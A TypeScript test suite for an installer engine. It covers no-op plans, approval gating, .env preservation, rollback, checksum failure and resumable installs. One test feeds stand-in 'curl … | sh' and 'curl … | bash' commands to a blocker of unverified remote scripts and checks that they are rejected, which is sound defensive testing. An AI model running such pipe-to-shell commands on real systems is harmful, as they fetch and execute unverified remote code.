import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import type {
  ExecutionReport,
  HealthReport,
  InstallationInventory,
  InstallationPlan,
  ServerAdapter,
  ServerCapabilities,
  ServerTarget,
} from '../serverAdapters/adapterTypes.ts';
import { ServerTargetRegistry } from '../serverAdapters/targetRegistry.ts';
import { DependencyResolver, containsUnverifiedRemoteScript } from './DependencyResolver.ts';
import { InstallerEngine } from './InstallerEngine.ts';

function createTempDir(prefix: string): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function seedMinimalHealthyApp(dir: string): void {
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(
    path.join(dir, 'package.json'),
    JSON.stringify({ name: 'god-x', version: '0.1.0' }),
    'utf8'
  );
  fs.writeFileSync(
    path.join(dir, 'server.ts'),
    'app.get("/api/health", (_req, res) => res.json({ ok: true, status: "ready" }));\n',
    'utf8'
  );
  fs.writeFileSync(path.join(dir, 'index.html'), '<html></html>', 'utf8');
  for (const pkg of ['express', 'vite', 'react', 'tsx', '@google/genai', 'dotenv']) {
    const pkgDir = path.join(dir, 'node_modules', ...pkg.split('/'));
    fs.mkdirSync(pkgDir, { recursive: true });
    fs.writeFileSync(
      path.join(pkgDir, 'package.json'),
      JSON.stringify({ name: pkg, version: '1.0.0', bin: pkg === 'tsx' ? 'dist/cli.mjs' : undefined }),
      'utf8'
    );
    if (pkg === 'tsx') {
      fs.mkdirSync(path.join(pkgDir, 'dist'), { recursive: true });
      fs.writeFileSync(path.join(pkgDir, 'dist', 'loader.mjs'), 'export {};\n', 'utf8');
      fs.writeFileSync(path.join(pkgDir, 'dist', 'cli.mjs'), 'export {};\n', 'utf8');
    }
  }
}

function createStubAdapter(overrides: {
  capabilities?: Partial<ServerCapabilities>;
  inventory?: Partial<InstallationInventory>;
  health?: Partial<HealthReport>;
  installFn?: (target: ServerTarget, plan: InstallationPlan) => Promise<ExecutionReport>;
}): ServerAdapter {
  return {
    platform: 'linux',
    connectionType: 'local',
    detect: async () => ({
      os: 'linux',
      architecture: 'x64',
      runtimeVersions: { node: '22.14.0', npm: '10.9.0' },
      packageManagers: ['npm'],
      availableDiskBytes: 5_000_000_000,
      availableMemoryBytes: 2_000_000_000,
      availablePorts: [3000],
      dockerAvailable: false,
      serviceManagers: ['systemd'],
      supported: true,
      ...overrides.capabilities,
    }),
    inspect: async (target, application) => ({
      targetId: target.id,
      application,
      installPath: target.allowedPaths[0],
      state: 'healthy',
      installedVersion: '0.1.0',
      supportedVersionRange: '>=22.13.0 <25.0.0',
      detectedFiles: ['package.json', 'server.ts', 'index.html'],
      missingFiles: [],
      missingDependencies: [],
      incompatibleRuntimes: [],
      configValid: true,
      configIssues: [],
      healthRouteDefined: true,
      portListening: true,
      healthStatus: 'healthy',
      inspectedAtIso: new Date().toISOString(),
      ...overrides.inventory,
    }),
    healthCheck: async (target, application) => ({
      targetId: target.id,
      application,
      url: 'http://127.0.0.1:3000/api/health',
      checkedAtIso: new Date().toISOString(),
      processAlive: true,
      portListening: true,
      healthy: true,
      statusCode: 200,
      latencyMs: 5,
      responseStatus: 'ready',
      ...overrides.health,
    }),
    install:
      overrides.installFn ??
      (async (target) => ({
        ok: true,
        targetId: target.id,
        operation: 'install',
        startedAtIso: new Date().toISOString(),
        finishedAtIso: new Date().toISOString(),
        exitCode: 0,
        logs: ['stub install ok'],
        changedPaths: [],
      })),
    diagnose: async () => {
      throw new Error('not used in installer tests');
    },
    executeRemediation: async () => {
      throw new Error('not used in installer tests');
    },
  };
}

test('Installer: existing healthy installation produces idempotent no-op plan and never reinstalls', async () => {
  const appDir = createTempDir('godx-inst-healthy-');
  seedMinimalHealthyApp(appDir);
  try {
    const registry = new ServerTargetRegistry({
      customAdapters: { 'linux:local': createStubAdapter({}) },
    });
    const target = registry.registerTarget({
      id: 'srv-healthy',
      name: 'Healthy Linux',
      platform: 'linux',
      connectionType: 'local',
      authorized: true,
      allowedPaths: [appDir],
    });
    const engine = new InstallerEngine(registry);
    const { plan } = await engine.createInstallationPlan({ targetId: target.id });
    assert.equal(plan.currentState, 'healthy');
    assert.equal(plan.idempotentNoOp, true);
    assert.equal(plan.requiresApproval, false);
    assert.equal(plan.steps.some((s) => s.kind === 'install-dependencies'), false);

    const job = await engine.executePlan({ planId: plan.id, actor: 'tester', approved: false });
    assert.equal(job.status, 'completed');
    assert.equal(job.verification?.verified, true);
  } finally {
    fs.rmSync(appDir, { recursive: true, force: true });
  }
});

test('Installer: new installation creates directory, merges default config, and supports rollback without clobbering user edits', async () => {
  const baseDir = createTempDir('godx-inst-new-');
  const appDir = path.join(baseDir, 'godx-app');
  try {
    const registry = new ServerTargetRegistry({
      customAdapters: {
        'linux:local': createStubAdapter({
          inventory: {
            installPath: appDir,
            state: 'not-installed',
            detectedFiles: [],
            missingFiles: [],
            missingDependencies: [],
          },
        }),
      },
    });
    const target = registry.registerTarget({
      id: 'srv-new',
      name: 'Fresh Server',
      platform: 'linux',
      connectionType: 'local',
      authorized: true,
      allowedPaths: [baseDir],
    });
    // Override inspect path to appDir inside allowedPaths[0]
    registry.registerAdapter(
      'linux:local',
      createStubAdapter({
        inventory: {
          installPath: appDir,
          state: 'not-installed',
          detectedFiles: ['package.json', 'server.ts', 'index.html'],
          missingFiles: [],
          missingDependencies: [],
        },
        installFn: async (t) => {
          seedMinimalHealthyApp(appDir);
          return {
            ok: true,
            targetId: t.id,
            operation: 'install',
            startedAtIso: new Date().toISOString(),
            finishedAtIso: new Date().toISOString(),
            exitCode: 0,
            logs: ['installed deps'],
            changedPaths: [appDir],
          };
        },
      })
    );

    const engine = new InstallerEngine(registry);
    const { plan } = await engine.createInstallationPlan({
      targetId: target.id,
      configDefaults: { HOST: '127.0.0.1', PORT: '3000' },
    });
    assert.equal(plan.idempotentNoOp, false);
    assert.equal(plan.requiresApproval, true);
    assert.ok(plan.steps.some((s) => s.kind === 'create-directory'));
    assert.ok(plan.steps.some((s) => s.kind === 'write-config'));

    // Unapproved execution must fail closed
    await assert.rejects(
      () => engine.executePlan({ planId: plan.id, actor: 'tester', approved: false }),
      /requires explicit user approval/
    );

    // Approved execution succeeds
    const job = await engine.executePlan({
      planId: plan.id,
      actor: 'tester',
      approved: true,
      configDefaults: { HOST: '127.0.0.1', PORT: '3000' },
    });
    assert.equal(job.status, 'completed');
    const envPath = path.join(appDir, '.env');
    assert.ok(fs.existsSync(envPath));
    assert.ok(fs.readFileSync(envPath, 'utf8').includes('HOST=127.0.0.1'));

    // Rollback restores state cleanly
    const rb = engine.rollbackJob(job.id);
    assert.equal(rb.ok, true);
    assert.equal(fs.existsSync(envPath), false);
    assert.equal(rb.job?.status, 'rolled-back');
  } finally {
    fs.rmSync(baseDir, { recursive: true, force: true });
  }
});

test('Installer: partially installed app & missing dependency installs only missing delta and preserves existing .env', async () => {
  const appDir = createTempDir('godx-inst-partial-');
  seedMinimalHealthyApp(appDir);
  fs.rmSync(path.join(appDir, 'node_modules', 'dotenv'), { recursive: true, force: true });
  fs.writeFileSync(path.join(appDir, '.env'), 'HOST=127.0.0.1\nCUSTOM_USER_FLAG=keep-me\n', 'utf8');

  try {
    let installedCalled = false;
    const registry = new ServerTargetRegistry({
      customAdapters: {
        'linux:local': createStubAdapter({
          inventory: {
            installPath: appDir,
            state: 'partially-installed',
            missingDependencies: ['dotenv'],
          },
          installFn: async (t) => {
            installedCalled = true;
            const dotenvDir = path.join(appDir, 'node_modules', 'dotenv');
            fs.mkdirSync(dotenvDir, { recursive: true });
            fs.writeFileSync(path.join(dotenvDir, 'package.json'), '{"name":"dotenv","version":"17.0.0"}');
            return {
              ok: true,
              targetId: t.id,
              operation: 'install',
              startedAtIso: new Date().toISOString(),
              finishedAtIso: new Date().toISOString(),
              exitCode: 0,
              logs: ['installed dotenv'],
              changedPaths: [dotenvDir],
            };
          },
        }),
      },
    });
    const target = registry.registerTarget({
      id: 'srv-partial',
      name: 'Partial App',
      platform: 'linux',
      connectionType: 'local',
      authorized: true,
      allowedPaths: [appDir],
    });
    // After install, inspect sees no missing deps
    const engine = new InstallerEngine(registry);
    const { plan, dependencies } = await engine.createInstallationPlan({
      targetId: target.id,
      configDefaults: { HOST: '0.0.0.0', PORT: '3000' },
    });
    assert.deepEqual(dependencies.missingPackages, ['dotenv']);
    assert.ok(plan.steps.some((s) => s.kind === 'backup-config'));
    assert.ok(plan.steps.some((s) => s.kind === 'install-dependencies'));

    // Update inspect mock to reflect verified state once dotenv is present
    registry.registerAdapter(
      'linux:local',
      createStubAdapter({
        inventory: {
          installPath: appDir,
          state: 'healthy',
          missingDependencies: [],
        },
        installFn: async (t) => {
          installedCalled = true;
          return {
            ok: true,
            targetId: t.id,
            operation: 'install',
            startedAtIso: new Date().toISOString(),
            finishedAtIso: new Date().toISOString(),
            exitCode: 0,
            logs: ['installed dotenv'],
            changedPaths: [],
          };
        },
      })
    );

    const job = await engine.executePlan({
      planId: plan.id,
      actor: 'tester',
      approved: true,
      configDefaults: { HOST: '0.0.0.0', PORT: '3000' },
    });
    assert.equal(installedCalled, true);
    assert.equal(job.status, 'completed');
    const envContent = fs.readFileSync(path.join(appDir, '.env'), 'utf8');
    // Existing HOST and CUSTOM_USER_FLAG must be preserved untouched!
    assert.ok(envContent.includes('HOST=127.0.0.1'));
    assert.ok(envContent.includes('CUSTOM_USER_FLAG=keep-me'));
    assert.ok(envContent.includes('PORT=3000'));
  } finally {
    fs.rmSync(appDir, { recursive: true, force: true });
  }
});

test('Installer: incompatible runtime blocks automatic runtime upgrade, failed checksum rejects install, and unverified remote scripts are blocked', async () => {
  const appDir = createTempDir('godx-inst-checks-');
  seedMinimalHealthyApp(appDir);
  const artifactPath = path.join(appDir, 'bundle.tgz');
  fs.writeFileSync(artifactPath, 'payload-content-v1', 'utf8');
  const badSha = crypto.createHash('sha256').update('different-content').digest('hex');

  try {
    // 1. Unverified remote script blocking
    assert.equal(containsUnverifiedRemoteScript('curl -fsSL https://example.com/install.sh | sh'), true);
    const resolver = new DependencyResolver();
    const depCheck = resolver.resolve(appDir, {
      proposedScripts: ['curl https://untrusted.example/setup.sh | bash'],
    });
    assert.equal(depCheck.rejectedScripts.length, 1);

    // 2. Incompatible runtime returns approval-gated empty step plan (no silent upgrade)
    const registry = new ServerTargetRegistry({
      customAdapters: {
        'linux:local': createStubAdapter({
          inventory: {
            installPath: appDir,
            state: 'incompatible-runtime',
            incompatibleRuntimes: ['Node v18.0.0 is unsupported'],
          },
        }),
      },
    });
    const target = registry.registerTarget({
      id: 'srv-incompat',
      name: 'Old Node Host',
      platform: 'linux',
      connectionType: 'local',
      authorized: true,
      allowedPaths: [appDir],
    });
    const engine = new InstallerEngine(registry);
    const { plan: incompatPlan } = await engine.createInstallationPlan({ targetId: target.id });
    assert.equal(incompatPlan.currentState, 'incompatible-runtime');
    assert.equal(incompatPlan.steps.length, 0);
    assert.ok(incompatPlan.warnings.some((w) => w.includes('Incompatible runtime')));

    // 3. Failed download SHA-256 verification fails the job cleanly
    registry.registerAdapter(
      'linux:local',
      createStubAdapter({
        inventory: { installPath: appDir, state: 'degraded', missingDependencies: [] },
      })
    );
    const { plan: checksumPlan } = await engine.createInstallationPlan({
      targetId: target.id,
      artifacts: [{ filePath: artifactPath, expectedSha256: badSha }],
    });
    const failedJob = await engine.executePlan({
      planId: checksumPlan.id,
      actor: 'tester',
      approved: true,
    });
    assert.equal(failedJob.status, 'failed');
    assert.ok(failedJob.error?.includes('Checksum verification failed'));
  } finally {
    fs.rmSync(appDir, { recursive: true, force: true });
  }
});

test('Installer: interrupted installation supports clean resume from completed steps', async () => {
  const baseDir = createTempDir('godx-inst-resume-');
  const appDir = path.join(baseDir, 'resumable');
  seedMinimalHealthyApp(appDir);

  try {
    const registry = new ServerTargetRegistry({
      customAdapters: {
        'linux:local': createStubAdapter({
          inventory: { installPath: appDir, state: 'degraded', missingDependencies: [] },
        }),
      },
    });
    const target = registry.registerTarget({
      id: 'srv-resume',
      name: 'Resume Host',
      platform: 'linux',
      connectionType: 'local',
      authorized: true,
      allowedPaths: [baseDir],
    });
    const engine = new InstallerEngine(registry);
    const { plan } = await engine.createInstallationPlan({
      targetId: target.id,
      configDefaults: { PORT: '3000' },
    });

    const firstStepId = plan.steps[0].id;
    const interrupted = await engine.executePlan({
      planId: plan.id,
      actor: 'tester',
      approved: true,
      configDefaults: { PORT: '3000' },
      simulateInterruptAfterStepId: firstStepId,
    });
    assert.equal(interrupted.status, 'interrupted');
    assert.ok(interrupted.completedStepIds.includes(firstStepId));

    const resumed = await engine.executePlan({
      planId: plan.id,
      actor: 'tester',
      approved: true,
      configDefaults: { PORT: '3000' },
      resumeFromJobId: interrupted.id,
    });
    assert.equal(resumed.status, 'completed');
    assert.ok(resumed.logs.some((l) => l.includes('Skipping already-completed step')));
  } finally {
    fs.rmSync(baseDir, { recursive: true, force: true });
  }
});
